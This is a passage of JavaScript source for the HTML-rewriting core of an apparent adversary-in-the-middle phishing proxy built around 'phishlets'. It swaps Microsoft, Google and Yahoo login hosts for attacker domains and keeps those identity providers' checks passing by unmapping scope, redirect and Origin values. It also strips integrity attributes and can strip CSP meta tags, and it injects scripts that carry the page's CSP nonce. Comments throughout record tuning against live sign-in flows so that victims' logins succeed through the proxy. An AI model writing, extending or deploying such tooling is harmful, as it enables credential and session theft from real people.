'use strict';

// Streaming HTML rewriter.
//
// Design notes
// ------------
// * Tokens come from parse5's SAX tokenizer (`parse5-sax-parser`, which is a
//   thin Transform around `parse5/lib/tokenizer`). We never regex a whole
//   document.
// * Tags are re-serialised from their token attributes, because a streaming
//   proxy cannot rely on byte offsets once chunks have been decoded. Attribute
//   order is preserved; quoting is normalised to double quotes.
// * Text tokens arrive entity-decoded, so text is re-escaped on output except
//   inside rawtext (`script`, `style`) where it is passed through verbatim.
// * Backpressure: `push()` returning false parks the `_transform` callback
//   until `_read()` fires. The body is never accumulated except for
//   `noscript` inner HTML (which must be parsed as HTML again).

const { Transform } = require('stream');
const { StringDecoder } = require('string_decoder');
const SAX = require('parse5-sax-parser');

const VOID = new Set([
  'area', 'base', 'basefont', 'bgsound', 'br', 'col', 'embed', 'frame', 'hr',
  'img', 'input', 'keygen', 'link', 'meta', 'param', 'source', 'track', 'wbr'
]);

const RAWTEXT_ESCAPE_FREE = new Set(['script', 'style', 'xmp', 'iframe', 'noembed', 'noframes', 'plaintext']);

const URL_ATTRS = new Set([
  'href', 'src', 'action', 'formaction', 'poster', 'data', 'cite', 'background',
  'longdesc', 'usemap', 'manifest', 'codebase', 'archive', 'xlink:href', 'ping',
  'profile', 'classid', 'icon'
]);

const SKIP_SCHEMES = /^(?:#|mailto:|tel:|javascript:|data:|blob:|about:|chrome:|file:|ftp:|ws:|wss:|sms:|magnet:|callto:|skype:)/i;

// Static-asset cache-busting (see the attribute rewriter). Process-scoped stamp:
// a deploy/restart changes every asset URL, so a poisoned CDN entry is skipped.
const CACHE_BUST = Date.now().toString(36);
const BUST_ATTRS = new Set(['src', 'href', 'poster', 'data']);
const BUST_TAGS = new Set(['script', 'link', 'img', 'source', 'video', 'audio', 'track']);

const NAMED_ENTITIES = { '&': '&amp;', '<': '&lt;', '>': '&gt;' };

function escapeText(s) {
  return String(s).replace(/[&<>]/g, (c) => NAMED_ENTITIES[c]);
}

function escapeAttr(s) {
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/"/g, '&quot;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/\u00a0/g, '&nbsp;');
}

function escapeRegExp(s) {
  return s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

function normaliseHost(h) {
  return String(h || '').trim().toLowerCase().replace(/\.$/, '');
}

// ---------------------------------------------------------------------------
// Host map
// ---------------------------------------------------------------------------

// Accepts [{orig, phish}] or {orig: phish}. Also accepts entries with
// `orig_sub`/`domain` shape coming straight from a phishlet.
function buildHostMap(hosts, baseDomain) {
  const entries = [];
  const push = (orig, phish) => {
    const o = normaliseHost(orig);
    const p = normaliseHost(phish);
    if (!o || !p || o === p) return;
    entries.push({ orig: o, phish: p });
  };

  if (Array.isArray(hosts)) {
    for (const h of hosts) {
      if (!h) continue;
      if (typeof h === 'string') {
        const [o, p] = h.split('=');
        push(o, p);
      } else if (h.orig) {
        push(h.orig, h.phish);
      } else if (h.domain) {
        const origHost = h.orig_sub ? `${h.orig_sub}.${h.domain}` : h.domain;
        const phishHost = h.phish_sub ? `${h.phish_sub}.${baseDomain}` : baseDomain;
        push(origHost, phishHost);
      }
    }
  } else if (hosts && typeof hosts === 'object') {
    for (const [o, p] of Object.entries(hosts)) push(o, p);
  }

  // Longest origin first so `a.b.c` wins over `b.c`.
  entries.sort((a, b) => b.orig.length - a.orig.length);

  const exact = new Map(entries.map((e) => [e.orig, e.phish]));
  const byDomain = new Map();
  for (const e of entries) {
    const parts = e.orig.split('.');
    if (parts.length >= 2) {
      const parent = parts.slice(-2).join('.');
      if (!byDomain.has(parent)) byDomain.set(parent, e.phish);
    }
  }

  // `microsoftonline.com` is a real registrable domain with NO A record; only
  // `login.microsoftonline.com` answers. A page that names the bare domain must
  // land on that entry's phish host, not the apex, and the drift has to remember
  // the sub-qualified upstream or every request 502s with ENOTFOUND. First entry
  // declared for the parent wins (`login` before `passwordreset`).
  const bare = new Map();
  const baseName = normaliseHost(baseDomain);
  for (const h of Array.isArray(hosts) ? hosts : []) {
    if (!h || typeof h !== 'object' || !h.domain || !h.orig_sub || !baseName) continue;
    const domain = normaliseHost(h.domain);
    const parts = domain.split('.');
    if (parts.length < 2) continue;
    const parent = parts.slice(-2).join('.');
    // A `www` form is the canonical target for the bare domain (`office.com`
    // 301s to `www.office.com`); let it override a deeper entry like
    // `outlook.office.com`.
    if (!bare.has(parent) || normaliseHost(h.orig_sub) === 'www') {
      bare.set(parent, {
        phish: h.phish_sub ? `${normaliseHost(h.phish_sub)}.${baseName}` : baseName,
        orig: `${normaliseHost(h.orig_sub)}.${domain}`
      });
    }
  }

  // Lessons learned from the parent-domain fallback below: the phish host alone
  // does not say which upstream parent it came from, and `resolveUpstream`
  // cannot always recover it (the apex entry swallows every `*.` suffix). Keep
  // the exact orig host so a drift host the page referenced resolves back to
  // where it actually came from.
  const drift = new Map();

  const map = {
    entries, exact, byDomain, bare, baseDomain, drift
  };
  return map;
}

const DRIFT_MAX = 4096;

function rememberDrift(map, phishHost, origHost) {
  if (!map.drift || map.drift.has(phishHost)) return;
  if (map.drift.size >= DRIFT_MAX) map.drift.delete(map.drift.keys().next().value);
  map.drift.set(phishHost, origHost);
}

// The drift rule turns a host the IdP added *after* the phishlet was written
// (`aadcdn.msauth.net` when we mapped `aadcdn.msftauth.net`) into a name on our
// base domain. The sub of the NEW host carries over, and the target is the BASE
// domain - never the target's phish_sub, which would glue two prefixes together
// (`aadcdn.logincdn.<base>`, a name nothing serves and nothing can certify).
function mapHost(host, map) {
  const h = normaliseHost(host);
  if (!h) return null;
  if (map.exact.has(h)) return map.exact.get(h);
  for (const e of map.entries) {
    if (h.endsWith(`.${e.orig}`)) return `${h.slice(0, h.length - e.orig.length - 1)}.${e.phish}`;
  }
  // Parent-domain fallback absorbs IdP drift (a new `foo.msauth.net` still
  // routes to the phish base instead of leaking straight to Microsoft).
  const parts = h.split('.');
  if (parts.length >= 2) {
    const parent = parts.slice(-2).join('.');
    if (parts.length === 2 && map.bare) {
      // A bare registrable domain (`microsoftonline.com`) is not servable on its
      // own: route it to the entry that declares the sub, and remember THAT
      // upstream so the request does not 502 on the bare name.
      const hit = map.bare.get(h);
      if (hit) {
        rememberDrift(map, hit.phish, hit.orig);
        return hit.phish;
      }
    }
    if (map.byDomain.has(parent)) {
      const sub = parts.slice(0, -2).join('.');
      if (map.baseDomain) {
        const mapped = sub ? `${sub}.${map.baseDomain}` : map.baseDomain;
        rememberDrift(map, mapped, h);
        return mapped;
      }
      // Without a base domain (bare buildHostMap(hosts) in tests), keep the
      // historical behaviour.
      const target = map.byDomain.get(parent);
      return sub ? `${sub}.${target}` : target;
    }
  }
  return null;
}

// Textual host replacement used for inline <script>/<style> text, meta content,
// query strings and any string attribute that may embed a URL.
//
// We match *whole hostnames* rather than mapped hosts as substrings. That is
// what makes percent-encoded redirect targets (`continue=https%3A%2F%2F...`),
// subdomain drift and lookalike strings (`xlogin.microsoftonline.com`) all
// behave: every hostname token is resolved through the same `mapHost` used for
// real URLs, so there is exactly one mapping rule in the codebase.
// Map every hostname token in a free-form string. Handles the case where a
// token is glued to a preceding percent-escape: in
// `continue=https%3A%2F%2Fmyaccount.google.com` the tokenizer sees
// `2Fmyaccount.google.com`, because `%` is not a token character. Two hex
// digits directly after a `%` are part of the escape, not the hostname, so
// peel them off and put them back untouched.
//
// When the map carries a proxy port (set by compilePhishlet from the app's
// config), a mapped host also gains `:<port>`. Google writes its `continue=`
// targets as bare absolute URLs, so without this the victim is bounced to
// port 443, where nothing listens - the browser shows ERR_CONNECTION_REFUSED
// even though every other part of the flow worked.
// Character test for a hostname run. Kept as char-code comparisons rather than
// a regex: `mapHostTokens` runs over multi-megabyte JS bundles, and a regex with
// a leading `[A-Za-z0-9]*` backtracks O(n^2) on a long dotless base64 run
// (`custom-oneds` has a 355k-char one, which took >40s to rewrite).
function isTokenChar(ch) {
  return (ch >= 'a' && ch <= 'z') || (ch >= 'A' && ch <= 'Z') ||
    (ch >= '0' && ch <= '9') || ch === '.' || ch === '-';
}

// Map one maximal run of token characters. Edge `.`/`-` are not part of a
// hostname; they stay outside the token and are re-attached untouched.
function mapToken(raw, whole, start, end, map, portSuffix) {
  const lead = raw.match(/^[.-]*/)[0];
  const trail = raw.slice(lead.length).match(/[.-]*$/)[0];
  let host = raw.slice(lead.length, raw.length - trail.length);
  if (!host || !host.includes('.')) return raw;

  let prefix = '';
  if (/^[0-9A-Fa-f]{2}/.test(host) && whole[start - 1] === '%') {
    prefix = host.slice(0, 2);
    host = host.slice(2);
  }
  if (!host || !host.includes('.')) return raw;
  if (/^\d+(?:\.\d+)+$/.test(host)) return raw; // version strings / IPs
  // `https://<host>/.default` is an AAD *identifier URI* (a resource), resolved
  // by exact string, not by DNS. MSAL sends it as the scope. Rewriting it to our
  // host yields `AADSTS500011: resource principal ... was not found`, so keep
  // the real host (and no proxy port) for a `/.default` scope.
  if (/^\/\.default\b/i.test(whole.slice(end))) return raw;
  const mapped = mapHost(host, map);
  if (!mapped) return raw;
  // Already has an explicit port after it? Leave it alone.
  const next = whole[end];
  return lead + prefix + mapped + (next === ':' ? '' : portSuffix) + trail;
}

function mapHostTokens(str, map) {
  if (typeof str !== 'string' || !str || !map.entries.length) return str;
  const portSuffix = portSuffixFor(map);
  let out = '';
  let i = 0;
  const n = str.length;
  while (i < n) {
    const start = i;
    while (i < n && isTokenChar(str[i])) i++;
    if (i === start) { out += str[i]; i++; continue; }
    out += mapToken(str.slice(start, i), str, start, i, map, portSuffix);
  }
  return out;
}

// `:<port>` to append to our own hosts, or ''. Applies only when the proxy
// listens somewhere other than 443 - on 443 the port is implicit and adding it
// would make URLs uglier for no benefit.
function portSuffixFor(map) {
  const port = Number(map && map.port);
  return port && port !== 443 ? `:${port}` : '';
}

function buildTextReplacer(map) {
  if (!map.entries.length) return (s) => s;
  return (text) => mapHostTokens(text, map);
}

// ---------------------------------------------------------------------------
// URL rewriting
// ---------------------------------------------------------------------------

// Replace mapped hostnames inside a free-form string (query values,
// percent-encoded redirect targets). Hostnames are ASCII, so they survive
// percent-encoding untouched and can be swapped in place without a
// decode/re-encode round trip.
function replaceEmbeddedHosts(str, map) {
  if (typeof str !== 'string' || !str || !map.entries.length) return str;
  return mapHostTokens(str, map);
}

function splitUrl(value) {
  const m = /^([a-zA-Z][a-zA-Z0-9+.-]*:)?(\/\/[^/?#]*)?([/?][^#]*)?(#.*)?$/.exec(value);
  if (!m) return { scheme: '', authority: null, rest: value, hash: '' };
  return { scheme: m[1] || '', authority: m[2] || null, rest: m[3] || '', hash: m[4] || '' };
}

// Hosts embedded in a query string usually need rewriting (`continue=`), but
// `scope=`, `resource=` and `redirect_uri=` are *identifier URIs*: AAD/Google
// resolve them by exact string, so rewriting yields
// `AADSTS500011` (scope) or `AADSTS50011` (redirect_uri).
const KEEP_HOSTS = new Set(['scope', 'resource', 'redirect_uri', 'post_logout_redirect_uri']);

// `scope=` / `resource=` are AAD identifier URIs (resources): AAD resolves them by
// exact string, not by DNS. The page builds them on the phish host
// (`https://outlook.<base>:8443/.default`), which AAD does not know, giving
// `AADSTS500011: resource principal ... was not found`. Unmap our hosts back to
// the real origin (and drop our port) so AAD resolves the resource.
function unmapScopeValue(value, map) {
  if (typeof value !== 'string' || !value || !map.entries.length) return value;
  let dec;
  try {
    dec = decodeURIComponent(value.replace(/\+/g, ' '));
  } catch (err) {
    dec = value;
  }
  const port = map.port && Number(map.port) !== 443 ? `:${map.port}` : '';
  for (const e of map.entries) {
    const re = new RegExp(escapeRegExp(e.phish) + (port ? `(?:${escapeRegExp(port)})?` : ''), 'gi');
    dec = dec.replace(re, e.orig);
  }
  return encodeURIComponent(dec);
}

// MSAL on the modern Outlook web asks for an MSA resource scope
// (`service::outlook.office.com::MBI_SSL`) against the MSA-only `consumers`
// tenant. When the proxy re-points that request at `common` (which covers both
// work and consumer account types), AAD rejects the MSA resource for a WORK
// tenant with AADSTS500015 ("MSA provisioned resources are not supported").
// Swap it for the equivalent AAD resource scope so a work account can mint a
// token. Operates on a URL query or an x-www-form-urlencoded body, both encoded
// and raw.
const MSA_RESOURCE_SCOPE = 'service::outlook.office.com::MBI_SSL';
const MSA_RESOURCE_SCOPE_ENC = 'service%3A%3Aoutlook.office.com%3A%3AMBI_SSL';
const AAD_RESOURCE_SCOPE_ENC = 'https%3A%2F%2Foutlook.office.com%2F.default';
function rewriteAadScope(value) {
  if (typeof value !== 'string' || !value) return value;
  return value
    .split(MSA_RESOURCE_SCOPE_ENC).join(AAD_RESOURCE_SCOPE_ENC)
    .split(MSA_RESOURCE_SCOPE).join(AAD_RESOURCE_SCOPE_ENC);
}

function rewriteQueryAndFragment(rest, map) {
  const q = rest.indexOf('?');
  if (q === -1) return replaceEmbeddedHosts(rest, map);
  const path = rest.slice(0, q);
  const query = rest.slice(q + 1);
  const kept = query.split('&').map((kv) => {
    const eq = kv.indexOf('=');
    const key = (eq === -1 ? kv : kv.slice(0, eq)).toLowerCase();
    if (KEEP_HOSTS.has(key)) {
      if ((key === 'scope' || key === 'resource') && eq !== -1) {
        return kv.slice(0, eq + 1) + unmapScopeValue(kv.slice(eq + 1), map);
      }
      return kv;
    }
    return replaceEmbeddedHosts(kv, map);
  });
  return replaceEmbeddedHosts(path, map) + '?' + kept.join('&');
}

// Every mapping that can be un-mapped: declared entries plus the hosts learned
// by the drift rule. Drift matters here: a host the IdP pulled in after the
// phishlet was written (account.microsoft.com on the MSA identity-confirm hop)
// has no declared entry, so without this its phish name would be the one sent
// back upstream as Origin/Referer and embedded in bodies.
function unmapPairs(map) {
  if (!map) return [];
  const list = map.entries.slice();
  if (map.drift) for (const [phish, orig] of map.drift) list.push({ phish, orig });
  return list.sort((a, b) => String(b.phish).length - String(a.phish).length);
}

// Reverse of rewriteUrl for headers that must go upstream as the REAL origin:
// Origin/Referer. Maps our phish host back to the original and drops the proxy
// port. Some IdPs whitelist the Origin (Yahoo's GUCE answers 403 for an unknown
// one), so the browser's `https://ylogin.<apex>` must arrive as
// `https://login.yahoo.com`.
function unmapUrl(value, map) {
  if (typeof value !== 'string' || !value) return value;
  const entries = unmapPairs(map);
  if (!entries.length) return value;
  let out = value;
  for (const e of entries) {
    if (!e.phish || !e.orig) continue;
    const re = new RegExp(escapeRegExp(e.phish) + (map.port && Number(map.port) !== 443 ? `(?:\\:${map.port})?` : ''), 'i');
    out = out.replace(re, e.orig);
  }
  return out;
}

// Global variant for a free-text/urlencoded payload that embeds several URLs
// (Google's batchexecute `f.req` carries `continue`/`followup`/`origin` as JSON
// strings, percent-encoded around them). Google validates those values against
// its own hosts, so every phish host in an upstream body must go back to the
// real one. The host characters themselves are unreserved, so replacing the
// bare host is safe even when the separators are still `%2F`-encoded.
function unmapHostsInText(text, map) {
  if (typeof text !== 'string' || !text) return text;
  const entries = unmapPairs(map);
  if (!entries.length) return text;
  let out = text;
  for (const e of entries) {
    if (!e.phish || !e.orig) continue;
    const re = new RegExp(escapeRegExp(e.phish) + (map.port && Number(map.port) !== 443 ? `(?:\\:${map.port})?` : ''), 'gi');
    out = out.replace(re, e.orig);
  }
  return out;
}

// The same identifier-URI fix, but for an *inbound request* query. A page builds
// MSAL's `/authorize?...&scope=https://outlook.<base>:8443/.default` and the
// proxy forwards the path verbatim, so AAD sees our host. Unmap scope/resource
// on the way upstream.
function rewriteRequestQuery(pathWithQuery, map) {
  const q = pathWithQuery.indexOf('?');
  if (q === -1) return pathWithQuery;
  const path = pathWithQuery.slice(0, q);
  const query = pathWithQuery.slice(q + 1);
  const parts = query.split('&').map((kv) => {
    const eq = kv.indexOf('=');
    const key = (eq === -1 ? kv : kv.slice(0, eq)).toLowerCase();
    // `l` is our lure token: the proxy adds it to the browser URL but no IdP
    // knows it. Forwarding it made Yahoo treat the request as a different
    // navigation and skip to a device challenge. Drop it upstream.
    if (key === 'l' && eq !== -1) return '';
    if ((key === 'scope' || key === 'resource' || key === 'redirect_uri') && eq !== -1) {
      return kv.slice(0, eq + 1) + unmapScopeValue(kv.slice(eq + 1), map);
    }
    // Google validates that `continue`/`followup` point at a Google-owned host
    // and answers 400 ("malformed") for anything else. The response Location
    // rewrite turns Google's valid `continue=accounts.google.com` into our
    // `accounts.<base>`, so unmap those params back upstream or the next hop
    // 400s. `next` and Microsoft's `redirect_uri` are handled the same way.
    // Yahoo carries a `done=` (its post-login landing): left mapped, its login
    // challenge binds the session to our apex and the password/validate step
    // answers `session-expired` even though the username step passed.
    if ((key === 'continue' || key === 'followup' || key === 'next' || key === 'pmpo' || key === 'done' || key === 'fallback_url') && eq !== -1) {
      // Value is usually percent-encoded (the `:` in the port is `%3A`), so
      // decode, unmap, re-encode.
      let dec = kv.slice(eq + 1);
      try { dec = decodeURIComponent(dec.replace(/\+/g, ' ')); } catch (e) { /* keep raw */ }
      return kv.slice(0, eq + 1) + encodeURIComponent(unmapUrl(dec, map));
    }
    return kv;
  });
  const kept = parts.filter(Boolean).join('&');
  return kept ? `${path}?${kept}` : path;
}

// Same fix for an x-www-form-urlencoded request body: MSAL's token exchange
// POSTs `redirect_uri=`/`scope=`, which must match what /authorize sent upstream
// (unmapped) or AAD answers 400.
function rewriteFormBody(bodyText, map) {
  if (!map || !map.entries || !map.entries.length || typeof bodyText !== 'string' || !bodyText) return bodyText;
  const ct = null;
  return bodyText.split('&').map((kv) => {
    const eq = kv.indexOf('=');
    const key = (eq === -1 ? kv : kv.slice(0, eq)).toLowerCase();
    if ((key === 'scope' || key === 'resource' || key === 'redirect_uri') && eq !== -1) {
      return kv.slice(0, eq + 1) + unmapScopeValue(kv.slice(eq + 1), map);
    }
    return kv;
  }).join('&');
}

function rewriteUrl(value, map, baseHref) {
  if (typeof value !== 'string') return value;
  const raw = value;
  const trimmed = raw.trim();
  if (!trimmed) return raw;

  if (baseHref !== undefined && baseHref !== null && trimmed.startsWith('/') && !trimmed.startsWith('//')) {
    // Relative to root: leave alone; the document origin is already the
    // phish host. Kept explicit so callers can reason about it.
    return raw;
  }
  if (trimmed === '#' || SKIP_SCHEMES.test(trimmed)) return raw;

  const { scheme, authority, rest, hash } = splitUrl(trimmed);
  // Only https (and scheme-relative) URLs may carry our nonstandard port; an
  // http:// link pairs with the plain listener, not the TLS one.
  const mayCarryPort = scheme === '' || scheme.toLowerCase() === 'https:';
  const portSuffix = mayCarryPort ? portSuffixFor(map) : '';

  if (authority) {
    const hostPort = authority.slice(2);
    const portAt = hostPort.lastIndexOf(':');
    const hasPort = portAt > -1 && /^\d+$/.test(hostPort.slice(portAt + 1));
    const host = hasPort ? hostPort.slice(0, portAt) : hostPort;
    let port = hasPort ? hostPort.slice(portAt) : '';
    const mapped = mapHost(host, map);
    // Query/fragment may carry a percent-encoded redirect target
    // (`continue=https%3A%2F%2Fmyaccount.google.com`), which also needs the
    // phish host or Google bounces off-site mid-login.
    const tail = rewriteQueryAndFragment(rest, map) + replaceEmbeddedHosts(hash, map);
    if (mapped) {
      // Explicit upstream port is dropped (443/80 are implicit upstream); our
      // own nonstandard port must then be re-applied or the browser dials 443
      // and is refused.
      if (port === ':443' || port === ':80') port = '';
      if (!port) port = portSuffix;
      return `${scheme}//${mapped}${port}${tail}`;
    }
    return `${scheme}//${host}${port}${tail}`;
  }

  // No authority: an embedded host such as "login.microsoftonline.com/path".
  if (/^[a-z0-9-]+(\.[a-z0-9-]+)+([/:?#]|$)/i.test(trimmed)) {
    const firstLabel = trimmed.split(/[/?#]/)[0];
    const mapped = mapHost(firstLabel, map);
    if (mapped) {
      const suffix = portSuffixFor(map);
      const hasExplicit = /:\d+(?=[/?#]|$)/.test(trimmed.split(/[/?#]/)[0].slice(firstLabel.length));
      return trimmed.replace(firstLabel, mapped) + (hasExplicit ? '' : suffix);
    }
  }
  return replaceEmbeddedHosts(raw, map);
}

// srcset grammar is "url [descriptor], url [descriptor]". A `data:` URL may
// itself contain commas, so a plain split(',') corrupts it. Parse properly.
function rewriteSrcset(value, map, baseHref) {
  if (typeof value !== 'string') return value;
  const src = value;
  const out = [];
  let i = 0;
  const n = src.length;
  const isSpace = (c) => c === ' ' || c === '\t' || c === '\n' || c === '\r' || c === '\f';

  while (i < n) {
    while (i < n && (isSpace(src[i]) || src[i] === ',')) i++;
    if (i >= n) break;

    const urlStart = i;
    let inUrl = true;
    while (i < n && inUrl) {
      const c = src[i];
      if (isSpace(c)) inUrl = false;
      else if (c === ',' && !/^data:/i.test(src.slice(urlStart, i))) inUrl = false;
      else i++;
    }
    const url = src.slice(urlStart, i);

    let descEnd = i;
    while (descEnd < n && src[descEnd] !== ',') descEnd++;
    const desc = src.slice(i, descEnd);

    out.push(rewriteUrl(url, map, baseHref) + desc.replace(/\s+$/, ''));
    i = descEnd + 1;
  }

  if (out.length === 0) return value;
  return out.join(', ');
}

const CSP_REWRITE = /(https?:\/\/[^\s'";,]+)/g;

function rewriteCspContent(value, replaceHosts) {
  if (typeof value !== 'string') return value;
  return value.replace(CSP_REWRITE, (m) => replaceHosts(m));
}

function rewriteMetaRefresh(content, map) {
  if (typeof content !== 'string') return content;
  return content.replace(/(url\s*=\s*)(['"]?)([^'";]+)\2/i, (m, p, q, url) => p + q + rewriteUrl(url, map) + q);
}

// A meta `content` that is a BARE hostname (no scheme, no slashes) is invisible
// to URL rewriting — e.g. <meta name="oath:guce:consent-host"
// content="guce.yahoo.com">. Left alone, the page then calls the real host
// cross-origin (CORS failure) instead of ours. Only rewrite host-shaped values.
const BARE_HOST = /^[a-z0-9.-]+$/i;
function rewriteMetaHost(value, replaceHosts) {
  if (typeof value !== 'string' || !replaceHosts) return value;
  const v = value.trim();
  if (!v || v.indexOf('.') === -1 || !BARE_HOST.test(v)) return value;
  return replaceHosts(v);
}

// ---------------------------------------------------------------------------
// RSC flight rows
// ---------------------------------------------------------------------------

// React Server Components ship their payload as a "flight stream" inside inline
// `self.__next_f.push([1,"..."])` scripts. Every row is either
//   * `<id>:<tag><content>\n`                (newline-terminated), or
//   * `<id>:<tag><hexlen>,<content>`         (length-prefixed, NO terminator)
// and the length-prefixed tag set is exactly the one the client's reader
// (`ReactFlightClient`) switches to byte-length mode for. `T` is the only one
// that carries text/hostnames in practice; the others are typed arrays/base64.
//
// The trap: we rewrite hostnames *inside* those rows, which changes a row's byte
// length, but the `<hexlen>` prefix is generated once upstream and is not ours
// to trust after the edit. When it drifts the reader consumes the wrong number
// of bytes, the rest of the stream desyncs, and Next throws React #412
// ("closed incomplete") — the whole page falls to "Something went wrong".
//
// So: parse the stream the way the reader does (newline rows to their \n,
// length rows by their declared length), rewrite each row's content, and
// re-emit length-prefixed rows with a corrected hex byte length.
const FLIGHT_LENGTH_TAGS = new Set([
  'T', 'A', 'O', 'o', 'b', 'U', 'S', 's', 'L', 'l', 'G', 'g', 'M', 'm', 'V'
]);

function fixFlightRows(flight, replaceHosts) {
  if (typeof flight !== 'string' || !flight || !replaceHosts) return flight;
  const n = flight.length;
  let out = '';
  let i = 0;
  while (i < n) {
    const colon = flight.indexOf(':', i);
    if (colon === -1) { out += flight.slice(i); break; }
    const id = flight.slice(i, colon);
    const tag = flight[colon + 1];
    const bodyAt = colon + 2;
    if (FLIGHT_LENGTH_TAGS.has(tag)) {
      const comma = flight.indexOf(',', bodyAt);
      if (comma === -1) { out += flight.slice(i); break; }
      const len = parseInt(flight.slice(bodyAt, comma), 16);
      const content = flight.slice(comma + 1, comma + 1 + len);
      const rewritten = replaceHosts(content);
      out += `${id}:${tag}${Buffer.byteLength(rewritten, 'utf8').toString(16)},${rewritten}`;
      i = comma + 1 + len;
    } else {
      let nl = flight.indexOf('\n', bodyAt);
      if (nl === -1) nl = n;
      out += `${id}:${tag}${replaceHosts(flight.slice(bodyAt, nl))}`;
      if (nl < n) out += '\n';
      i = nl + 1;
    }
  }
  return out;
}

const NEXT_F_PUSH = /self\.__next_f\.push\(\[1,("(?:[^"\\]|\\.)*")\]\)/g;

function jsStrLiteral(s) {
  // A `<script>` ends at the first `</script>`, so a raw `<` in the payload is
  // re-escaped; it decodes back to `<` and keeps the stream intact.
  return JSON.stringify(s).replace(/</g, '\\u003c');
}

// Rewrite the flight stream in place across the whole document. The client
// concatenates every push string, so row boundaries may span pushes; parsing the
// joined stream and folding the result back into the first push (the rest are
// emptied) keeps the scripts in their original document positions.
function fixRscFlightHtml(html, replaceHosts) {
  if (typeof html !== 'string' || html.indexOf('self.__next_f.push') === -1 || !replaceHosts) return html;
  NEXT_F_PUSH.lastIndex = 0;
  const spans = [];
  let m;
  while ((m = NEXT_F_PUSH.exec(html))) {
    const start = m.index + m[0].indexOf('"');
    spans.push({ start, end: m.index + m[0].length - 2, text: m[1] });
  }
  if (spans.length === 0) return html;
  const parts = [];
  for (const s of spans) {
    try { parts.push(JSON.parse(s.text)); } catch (err) { return html; }
  }
  const fixed = fixFlightRows(parts.join(''), replaceHosts);
  let out = html;
  for (let k = spans.length - 1; k >= 0; k--) {
    const lit = k === 0 ? jsStrLiteral(fixed) : '""';
    out = out.slice(0, spans[k].start) + lit + out.slice(spans[k].end);
  }
  return out;
}

// ---------------------------------------------------------------------------
// Token -> HTML core
// ---------------------------------------------------------------------------

class HtmlRewriter {
  constructor(options = {}) {
    this.map = options.hostMap || buildHostMap(options.hosts || [], options.baseDomain);
    this.replaceHosts = buildTextReplacer(this.map);
    this.policy = Object.assign({
      strip_integrity: true,
      rewrite_js: true,
      rewrite_css: true,
      strip_csp_meta: false,
      inject_base: false
    }, options.policy || {});
    this.baseHref = options.baseHref || null;
    this.injectJs = options.injectJs || '';
    this.injectCss = options.injectCss || '';
    // A page whose CSP has `script-src 'nonce-…'` blocks an injected inline
    // <script> unless it carries the same nonce. The relay takes it from the
    // response CSP header and passes it here.
    this.injectNonce = options.injectNonce || '';
    this.sink = options.sink || (() => {});
    this.stack = [];
    this.rawtext = null;
    this.noscriptDepth = 0;
    this.noscriptBuf = '';
    this.injectedJs = false;
    this.injectedCss = false;
    this.injectedBase = false;
    this.sawHtml = false;
    this.sawBody = false;
    this.doctypeEmitted = false;
    this.foreignDepth = 0;
    this.stats = { tags: 0, urls: 0, integrity: 0, jsRewrites: 0 };
  }

  write(s) {
    if (s) this.sink(s);
  }

  // Called when the SAX parser reports a doctype token.
  doctype(tok) {
    if (this.doctypeEmitted) return;
    this.doctypeEmitted = true;
    const pub = tok.publicId ? ` PUBLIC "${tok.publicId}"` : '';
    const sys = tok.systemId ? ` "${tok.systemId}"` : '';
    this.write(`<!DOCTYPE ${tok.name || 'html'}${pub}${sys}>`);
  }

  startTag(tok) {
    const tag = tok.tagName.toLowerCase();
    const attrs = [];
    let typeAttr = null;

    // A document that opens with <html> but omits a doctype gets one now, at
    // the start where it belongs. Appending it later would be ignored.
    if (tag === 'html' && !this.doctypeEmitted && !this.sawHtml) {
      this.doctypeEmitted = true;
      this.write('<!DOCTYPE html>');
    }

    for (const a of tok.attrs || []) {
      const name = (a.name || '').toLowerCase();
      if (!name) continue;
      let value = a.value;

      if (name === 'integrity' && this.policy.strip_integrity) {
        this.stats.integrity++;
        continue;
      }

      if (name === 'srcset' || name === 'imagesrcset') {
        value = rewriteSrcset(value, this.map, this.baseHref);
        this.stats.urls++;
      } else if (URL_ATTRS.has(name) && !(name === 'data' && tag !== 'object')) {
        if (name === 'ping') {
          value = String(value || '').split(/\s+/).filter(Boolean)
            .map((u) => rewriteUrl(u, this.map, this.baseHref)).join(' ');
        } else {
          value = rewriteUrl(value, this.map, this.baseHref);
        }
        // Cache-buster for static assets. Cloudflare caches on the origin's
        // `cache-control: max-age=31536000`; one empty 200 from a transient
        // upstream drop then poisons that URL for a year (blank AAD pages).
        // A per-process stamp makes every deploy address fresh URLs.
        if (BUST_ATTRS.has(name) && BUST_TAGS.has(tag) && /^https?:\/\//i.test(String(value || '')) &&
            !/[?&]__s=/.test(String(value))) {
          value = String(value) + (String(value).includes('?') ? '&' : '?') + '__s=' + CACHE_BUST;
        }
        this.stats.urls++;
      } else if (name === 'style') {
        value = this.rewriteCssText(value);
      } else if (name === 'content' && tag === 'meta') {
        value = rewriteMetaRefresh(value, this.map);
        value = rewriteCspContent(value, this.replaceHosts);
        // A meta value can also be a whole URL, frequently **scheme-relative**
        // (`content="//res.public.onecdn.static.microsoft/"` — OWA's cdnUrl /
        // devCdnUrl). Neither the refresh pass (wants `url=`) nor the bare-host
        // pass (rejects slashes) touches that, so the app kept loading its
        // bundle off the real CDN.
        if (typeof value === 'string' && /^\s*(\/\/|https?:\/\/)/i.test(value)) {
          value = rewriteUrl(value, this.map, '');
        }
        value = rewriteMetaHost(value, this.replaceHosts);
      } else if (this.policy.rewrite_js && /^on[a-z]+$/.test(name) && this.injectJsEligible(value)) {
        value = this.rewriteJsText(value);
      }

      if (name === 'type') typeAttr = String(value || '').toLowerCase();

      // parse5 exposes namespaced attributes (xlink:href, xml:lang) as
      // { prefix, name }; re-serialise them with the prefix or SVG icon
      // sprites break.
      const qualified = a.prefix ? `${a.prefix}:${name}` : name;
      attrs.push([qualified, value === undefined || value === null ? '' : String(value)]);
    }

    if (this.policy.strip_csp_meta && tag === 'meta') {
      const httpEquiv = attrs.find((a) => a[0] === 'http-equiv');
      if (httpEquiv && /content-security-policy/i.test(httpEquiv[1])) return;
    }

    this.stats.tags++;
    const attrStr = attrs.map(([n, v]) => ` ${n}="${escapeAttr(v)}"`).join('');
    const selfClose = tok.selfClosing && (this.foreignDepth > 0 || !VOID.has(tag));
    this.write(`<${tag}${attrStr}${selfClose ? ' /' : ''}>`);

    if (tag === 'html') this.sawHtml = true;
    if (tag === 'body') this.sawBody = true;

    if (this.policy.inject_base && !this.injectedBase && this.baseHref) {
      if (tag === 'head' || (!this.sawHtml && tag === 'meta')) {
